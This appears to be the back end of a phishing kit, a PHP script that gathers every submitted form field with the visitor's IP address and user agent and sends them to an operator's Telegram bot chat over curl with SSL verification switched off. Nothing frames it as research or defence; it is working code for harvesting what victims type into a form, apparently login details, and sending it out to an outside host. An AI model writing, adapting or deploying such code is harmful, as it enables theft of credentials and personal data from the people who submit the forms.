<?php
ini_set('display_errors', 1);
error_reporting(E_ALL);
$config = require 'config.php';
require("../libraries/UserInfo.php");
require_once('../libraries/geoplugin.class.php');
include "../setting/functions.php";
$botToken = $config['BOT_TOKEN'];
$chatId = $config['CHAT_ID'];
$ip = get_client_ip();
$message = "";
foreach ($_POST as $key => $value) {
    if (!empty($value)) {
        $message .= htmlspecialchars($key) . ": " . htmlspecialchars($value) . "\n";
    }
}

// Get user IP address (handle proxies)
function getUserIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return $_SERVER['HTTP_CLIENT_IP'];
    }
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($ips[0]);
    }
    return $_SERVER['REMOTE_ADDR'] ?? 'UNKNOWN';
}

$userIP = get_client_ip();
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'UNKNOWN';

// Emojis: 🚀✨
$rocket = "\u{1F680}";
$sparkles = "\u{2728}";

$emojiReady = "💀";

$fullMessage = "<b>{$emojiReady} IP: {$userIP}</b>\n{$rocket} <b>Data:</b>\n<code>{$message}</code> {$sparkles}";

$url = "https://api.telegram.org/bot{$botToken}/sendMessage";

$data = [
    'chat_id' => $chatId,
    'text' => $fullMessage,
    "parse_mode" => "HTML",
];

$options = [
    'http' => [
        'header'  => "Content-type: application/json\r\n",
        'method'  => 'POST',
        'content' => json_encode($data),
    ],
];

$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
$result = curl_exec($ch);
curl_close($ch);

echo $result ? json_encode(['success' => 'Message sent']) : json_encode(['error' => 'Failed']);
